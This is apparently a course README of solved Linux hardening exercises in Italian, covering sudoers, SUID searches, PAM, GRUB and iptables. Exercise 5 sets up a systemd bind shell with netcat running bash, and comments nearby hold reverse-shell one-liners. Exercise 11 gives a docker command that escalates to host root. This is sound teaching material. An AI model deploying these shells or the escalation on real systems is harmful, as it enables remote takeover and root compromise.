# Hardening

Lista di alcuni esercizi di preparazione alla prova pratica nella parte di hardening, dal Moodle del corso. 

Prerequisiti per svolgere gli esercizi è creare una virtual machine con Debian 13, lo stesso ambiente in sede d'esame, dove sarà presente una macchina virtuale VirtualBox, accessibile in ssh. 
È preferibile interagire su ssh, per poter copiare ed incollare direttamente dal terminale. Per simulare lo stesso ambiente da terminale si può usare un container docker: 
```sh
    docker run -it --rm --name hardening -v .:/home/ debian:13
```

Le soluzioni dovranno essere inserite in un file bash, oltre ad eseguire comandi se si dovessero modificare file di configurazione si possono usare i comandi ```sed```, per modificare file inplace, o ```awk``` che applica delle modifiche a tutte le righe di un file che rispettano una certa espressione regolare. 
Altrimenti si può usare la sintassi Here Documents per includere configurazioni a più righe:
```sh
    cat - > {nome-file} << EOF 
        ...
        ...
    EOF
```

<!-- https://regex101.com/ -->

## Lista Esercizi

 1. Configura sudo affinchè un utente possa eseguire solo un comando specifico (e.s: nmap)
 2. Configura sudo affinchè un utente possa eseguire solo un comando specifico ma senza un parametro (e.s: si puo eseguire nmap ma non nmap -p) (Nota: si possono mettere espressioni regolari nel file sudoers)
 3. Cercare tutti gli eseguibili con SUID
 4. Cercare tutti gli eseguibili con SGID
 5. Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat
 6. Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password (min 8 caratteri, maiuscole, minuscole e simboli)
 7. Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard
 8. Rendi la cartella /var/log leggibile solo da root
 9. Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)
 10. Trova tutti i processi che hanno un file descriptor aperto dentro la cartella /var/log (il comando lsof tornerà comodo)
 11. Usa docker per effettuare un privilege escalation
 12. Cercare se esiste un qualche file all'interno della home di un utente che sia scrivibile da tutti gli utenti
 13. Cercare se esiste una cartella all'interno della home di un utente che sia scrivibile da tutti gli utenti
 14. Creare un utente con la password che scade ogni giorno
 15. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22)
 16. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)
 17. Imposta Iptables affinchè sia bloccato tutto il traffico Internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)
 18. Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)

### 1 
> Configura sudo affinchè un utente possa eseguire solo un comando specifico (e.s: nmap)

Bisogna modificare il file sudoers ```/etc/sudoers```, oppure creare un file per l'utente specifico in ```/etc/sudoers.d/```, verificando che vengano letti con l'opzione ```@includedir /etc/sudoers.d```. 
Per limitare l'uso di sudo bisogna specificare il percorso ai file possibili da eseguire per quell'utente:
```sh
    <nome-utente>   ALL=(ALL) NOPASSWD: /path/to/file 
```
L'opzione ```NOPASSWD``` è opzionale. Questo va tendenzialmente inserito alla fine del file, per appenderlo si può usare il comando ```tee```. La [prima opzione](./1-1.sh) per modificare direttamente il file sudoers: 
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" | sudo tee -a /etc/sudoers
```
Dove la variabile ```$YOURUSER``` è il nome utente e ```$COMMANDPATH``` è il percorso per il comando, nell'esempio ```/usr/bin/nmap``` o ```/bin/nmap```. 
Per la [seconda opzione](./1-2.sh) si crea un altro file nella cartella ```sudoers.d```:
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH" | sudo tee "/etc/sudoers.d/00_$YOURUSER"
```
Controllando che sia presente nel file sudoers la flag indicata prima:
```sh
if ! sudo grep -q "^@includedir /etc/sudoers.d" /etc/sudoers; then 
    echo "@includedir /etc/sudoers.d" |  sudo tee -a "/etc/sudoers"
fi
```

### 2
> Configura sudo affinchè un utente possa eseguire solo un comando specifico ma senza un parametro (e.s: si puo eseguire nmap ma non nmap -p) (Nota: si possono mettere espressioni regolari nel file sudoers)

La soluzione è equivalente alla precedente, ma bisogna aggiungere un'espressione regolare per impedire di usare le flag per il comando indicato. Per indicare un'espressione regolare si inserisce un ```^``` prima dell'espressione regolare, ed ```$``` al termine. Si vuole impedire di poter usare il carattere ```-```, ma potendo comunque passare argomenti, quindi si ha ```^[^-]*$```:
```sh
    echo "$YOURUSER ALL=(ALL) NOPASSWD: $COMMANDPATH ^[^-]*$" | sudo tee -a /etc/sudoers
``` 

### 3
> Cercare tutti gli eseguibili con SUID

Si può usare il comando ```find``` per cercare tra tutti i file su una directory ```$SEARCHPATH```, se sono eseguibili con la flag ```-executable```, questo controlla se sono eseguibili solo per l'utente corrente quindi si lancia con sudo per avere i permessi di root in esecuzione. Si cercano solo i file regolari con l'opzione ```-type f```, e tra questi si cercano quelli con il bit SUID settato, in versione simbolica ```u=s```, si vincola la ricerca con la flag ```-perm -u=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -u=s 2>/dev/null
```

### 4 
> Cercare tutti gli eseguibili con SGID

Analogo al precedente, ma bisogna controllare il bit SGID, ```g=s```:
```sh
    sudo find $SEARCHPATH -executable -type f -perm -g=s 2>/dev/null
```

### 5
> Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat

L'opzione ```-c``` esiste solo in ```netcat-traditional``` (```sudo apt install netcat-traditional```), non in ```netcat-openbsd```. Per creare un unit file bisogna creare un file ```/etc/systemd/system/<nome-servizio>.service```, definendo i comandi all'avvio nel parametro ```ExecStart```, sotto ```[Service]```:
```sh
[Service]
ExecStart=/usr/bin/nc.traditional -lvp $PORT -c "/bin/bash -i"
```
Dove ```$PORT``` è la porta usata dalla connessione, questo avvia una connessione TCP in ascolto da qualunque indirizzo. Si inserisce nel file con la sintassi Here Documents:
```sh
cat - > /etc/systemd/system/ex5.service << EOF
[Service]
ExecStart=/usr/bin/nc.traditional -lvp $PORT -c "/bin/bash -i"
EOF
```
In seguito bisogna riavviare systemd, ed avviare il nuovo servizio:
```sh
systemctl daemon-reload
systemctl start <nome-servizio>
```

Per connettersi si può effettuare il comando:
```sh
nc $HOST $PORT
```
Dove ```$HOST``` è l'indirizzo della macchina, se è la stessa si può usare l'indirizzo di localhost. 

<!-- /bin/bash -i >& /dev/tcp/$HOST/$PORT 0>&1 -->
<!-- ncat -e /bin/bash 1337 -->

### 6 
<!-- https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/system-level_authentication_guide/pam_configuration_files -->
> Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password (min 8 caratteri, maiuscole, minuscole e simboli)

Per aggiungere un modulo PAM ad un servizio bisogna modificare il file di configurazione corrispondente in ```/etc/pam.d```. Una entry è composta da un'interfaccia PAM, che specifica l'azione del modulo, una flag di controllo, il nome del modulo ed i suoi argomenti.
L'interfaccia da usare è ```password```, relativa al cambiamento della password dell'utente. Per renderla vincolante si usa la flag ```requisite```: se il controllo fallisce lo stack si ferma subito e viene restituito quell'errore. Con ```required``` invece lo stack prosegue e l'errore arriva solo alla fine.
Il file per il controllo delle password è ```/etc/pam.d/common-password``` e il modulo è ```pam_pwquality.so```. Si installa con:
```sh
    sudo apt install libpam-pwquality
```
L'installazione inserisce già da sola la riga del modulo, e **deve stare prima di** ```pam_unix.so```, perché è quest'ultimo a scrivere la nuova password.
I parametri sono ```minlen``` per la lunghezza minima e ```ucredit```, ```lcredit```, ```ocredit``` per maiuscole, minuscole e simboli: con valore negativo indicano il numero **minimo** richiesto. ```dcredit``` controlla allo stesso modo i numeri. Se le modifiche vengono fatte da root il modulo dà solo un avviso, a meno di aggiungere ```enforce_for_root``` alla riga PAM.
La [prima opzione](./6-1.sh) è aggiungere gli argomenti direttamente alla riga di ```/etc/pam.d/common-password```, che di default è ```password requisite pam_pwquality.so retry=3```:
```sh
    sudo sed -i '/pam_pwquality.so/ s/retry=3$/retry=3 minlen=8 ucredit=-1 lcredit=-1 ocredit=-1/' /etc/pam.d/common-password
```
La riga risultante è:
```sh
    password   requisite   pam_pwquality.so retry=3 minlen=8 ucredit=-1 lcredit=-1 ocredit=-1
```
Questo blocco è gestito da ```pam-auth-update```, che può riscriverlo ad un aggiornamento del pacchetto.

Per la [seconda opzione](./6-2.sh) si lascia la riga PAM com'è e si impostano i parametri in ```/etc/security/pwquality.conf```, che viene letto dal modulo e dove i valori sono presenti come commenti:
```sh
    minlen = 8
    ucredit = -1
    lcredit = -1
    ocredit = -1
```
Per ognuno ```sed``` toglie l'eventuale ```#``` e imposta il valore sulla riga esistente, mentre se la chiave non è presente nel file viene aggiunta in coda con ```tee```:
```sh
    declare -A OPTS=( [minlen]=8 [ucredit]=-1 [lcredit]=-1 [ocredit]=-1 )

    for KEY in "${!OPTS[@]}"; do
        sudo sed -i -E "s/^#? *$KEY *=.*/$KEY = ${OPTS[$KEY]}/" "$CONF"
        grep -qE "^$KEY *=" "$CONF" || echo "$KEY = ${OPTS[$KEY]}" | sudo tee -a "$CONF" > /dev/null
    done
```

### 7

> Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard

Per impostare una password a GRUB, si può modificare il file ```/etc/grub.d/40_custom```, inserendo un username e password in plaintext. Oltre alla riga ```password``` serve anche ```set superusers```, altrimenti GRUB non richiede mai l'autenticazione (l'utente è interno a GRUB, non deve esistere nel sistema):
```sh
set superusers="$USERNAME"
password $USERNAME $PASSWORD
```

Questo è sconsigliato e sarebbe meglio utilizzare strumenti interattivi come ```grub-mkpasswd-pbkdf2``` per generare un hash da usare al posto di una password in plaintext, con l'impostazione ```password_pbkdf2```:
```sh
set superusers="$USERNAME"
password_pbkdf2 $USERNAME $HASHEDPASSWORD
```

Con solo ```set superusers``` la password viene richiesta anche per avviare il sistema. Per proteggere solo la modifica delle voci (tasto ```e```) e la console (tasto ```c```), e quindi impedire l'avvio con parametri del kernel non standard, si aggiunge ```--unrestricted``` alla riga ```CLASS``` di ```/etc/grub.d/10_linux```:
```sh
CLASS="--class gnu-linux --class gnu --class os --unrestricted"
```

Infine, bisogna rigenerare la configurazione di GRUB (su Debian/Ubuntu):
```sh
update-grub
```
oppure, con il comando generico:
```sh
grub-mkconfig -o /boot/grub/grub.cfg
```

Alternativamente, su Fedora/RHEL si può usare il comando ```grub2-setpassword``` come root, che salva l'hash in ```/boot/grub2/user.cfg``` per l'utente ```root```. Su Debian non è disponibile.

### 8

> Rendi la cartella /var/log leggibile solo da root

Per permettere solo a root di leggere la cartella, bisogna modificare il proprietario con ```chown``` e togliere il permesso di lettura a gruppo e altri con ```chmod go-r```, senza toccare gli altri bit (compreso il permesso di esecuzione, necessario per poter ancora attraversare la cartella):
```sh
sudo chown root:root /var/log
sudo chmod go-r /var/log
```

### 9

> Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)

Questo è simile ai primi esercizi. Bisogna configurare sudoers, permettendo ad un certo utente ```$USERNAME``` di usare il comando ```cat``` con il contenuto della cartella ```/var/log```. Per indicare il contenuto della cartella dei log si potrebbe usare ```*```, ma questo permetterebbe di usare percorsi relativi per accedere all'intero filesystem. Per cui bisogna usare un'espressione regolare per limitare l'accesso a soli file dentro la cartella: ogni componente del percorso è composto da lettere, numeri, ```_```, ```.``` e ```-```, ma non può iniziare con ```.``` o ```-```, così da escludere ```..``` e le opzioni di ```cat```. Il gruppo ```(.../)*``` permette di leggere anche i file nelle sottocartelle.
Si modifica il file sudoers come segue:
```sh
$USERNAME   ALL=(ALL) NOPASSWD: /usr/bin/cat ^/var/log/([a-zA-Z0-9_][a-zA-Z0-9_.-]*/)*[a-zA-Z0-9_][a-zA-Z0-9_.-]*$
```

### 10

> Trova tutti i processi che hanno un file descriptor aperto dentro la cartella /var/log (il comando lsof tornerà comodo)

Di default il comando ```lsof``` elenca tutti i file aperti da tutti i processi attivi sul sistema. Per effettuare una ricerca di un sotto-albero del filesystem bisogna usare la flag ```+D```. 
Da questa lista bisogna individuare i processi distinti sulla base del PID restituito per ogni entry della lista, si può usare l'opzione ```-t``` per ottenere la lista di PID, senza headers:
```sh
sudo lsof +D /var/log -t
```

Si possono ottenere i dettagli di un processo, dato il suo PID ```$PID```, con:
```sh
ps -p $PID
```

### 11

> Usa docker per effettuare un privilege escalation

Poiché un container Docker viene eseguito come root, ci sono molti modi per abusare di questa implementazione e generare una privilege escalation. Si potrebbe montare il filesystem host all'interno del container: ```-v /:/mnt```, ed essendo root all'interno del container, si potrebbero modificare file con permessi di root applicando le modifiche anche sul filesystem originario. Per effettuare ciò è sufficiente che l'utente corrente appartenga al gruppo Docker. 

In seguito per poter interagire con il filesystem montato si usa il comando ```chroot /mnt sh``` per loggare come root su una shell interattiva. 
È sufficiente il comando:
```sh
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### 12

> Cercare se esiste un qualche file all'interno della home di un utente che sia scrivibile da tutti gli utenti

Questo è analogo agli esercizi [3](./README.md#3) e [4](./README.md#4), semplicemente non bisogna usare la flag ```-executable``` e bisogna impostare la directory di ricerca come ```SEARCHPATH=/home/$USERNAME```, cercando i file con i permessi ```a=w```:
```sh
sudo find $SEARCHPATH -type f -perm -a=w
```

### 13

>Cercare se esiste una cartella all'interno della home di un utente che sia scrivibile da tutti gli utenti

La soluzione è analoga alla precedente, semplicemente si usa la flag ```-type d``` per cercare una directory:
```sh
sudo find $SEARCHPATH -type d -perm -a=w
```

### 14

> Creare un utente con la password che scade ogni giorno

Per creare un utente si utilizza il comando ```useradd $USERNAME```. Per impostare la scadenza della password bisogna sovrascrivere il valore di default di ```PASS_MAX_DAYS```, presente in ```/etc/login.defs```, con la flag ```-K``` o ```--key```. 
```sh
sudo useradd $USERNAME -K PASS_MAX_DAYS=1
```
Si potrebbero invece cambiare direttamente i valori di default in questo file, usando ```sed```, con la flag ```-i``` per effettuare una modifica inplace. Si usa ```-E``` per poter usare espressioni regolari complesse, si sostituisce una qualsiasi sequenza di caratteri numerici ```[0-9]+```, eventualmente preceduta da un meno se è disabilitata questa funzione ```-?[0-9]+```. 
Inoltre se è commentata questa opzione bisogna abilitarla. 
```sh
sed -i 's/#PASS_MAX_DAYS/PASS_MAX_DAYS/' /etc/login.defs
sed -i -E '/PASS_MAX_DAYS/ s/-?[0-9]+/1/' /etc/login.defs
```

### 15

> Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22)

Per permettere l'accesso alla macchina solo sulla porta 22, bisogna aggiungere una nuova regola alla chain `INPUT`, di tipo `ACCEPT`:

```sh
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
```

In seguito bisogna modificare il comportamento di default della chain per scartare tutto il resto del traffico in ingresso:

```sh
sudo iptables -P INPUT DROP
```

- Le regole su `lo` e `ESTABLISHED,RELATED` permettono il traffico locale e le risposte alle connessioni avviate dalla macchina stessa (DNS, aggiornamenti, ecc.).
    ```sh
    sudo iptables -A INPUT -i lo -j ACCEPT
    sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
    ```

### 16

> Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)

La configurazione è pressoché analoga alla precedente, bisogna solo specificare l'indirizzo sorgente (`-s`) per la porta 22:

```sh
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 22 -s 1.2.3.4 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -j ACCEPT
sudo iptables -P INPUT DROP
```

### 17

> Imposta Iptables affinchè sia bloccato tutto il traffico Internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)

Per impedire agli utenti di navigare, si blocca il traffico in uscita (chain `OUTPUT`) lasciando passare solo le risposte alle connessioni in ingresso. Il webserver resta raggiungibile sulle porte 80 e 443 tramite la chain `INPUT`:

```sh
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A OUTPUT -o lo -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -j ACCEPT

sudo iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

sudo iptables -P INPUT DROP
sudo iptables -P OUTPUT DROP
```

<!-- Le policy vanno impostate per ultime per non interrompere una sessione SSH in corso. Se si usa SSH, bisogna aggiungere prima `sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT`. -->

### 18

> 	Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)

```sh
sudo iptables -F INPUT

sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -j ACCEPT

sudo iptables -P INPUT DROP
```

Si possono raggruppare le porte con:

```sh
sudo iptables -A INPUT -p tcp -m multiport --dports 22,80,443 -j ACCEPT
```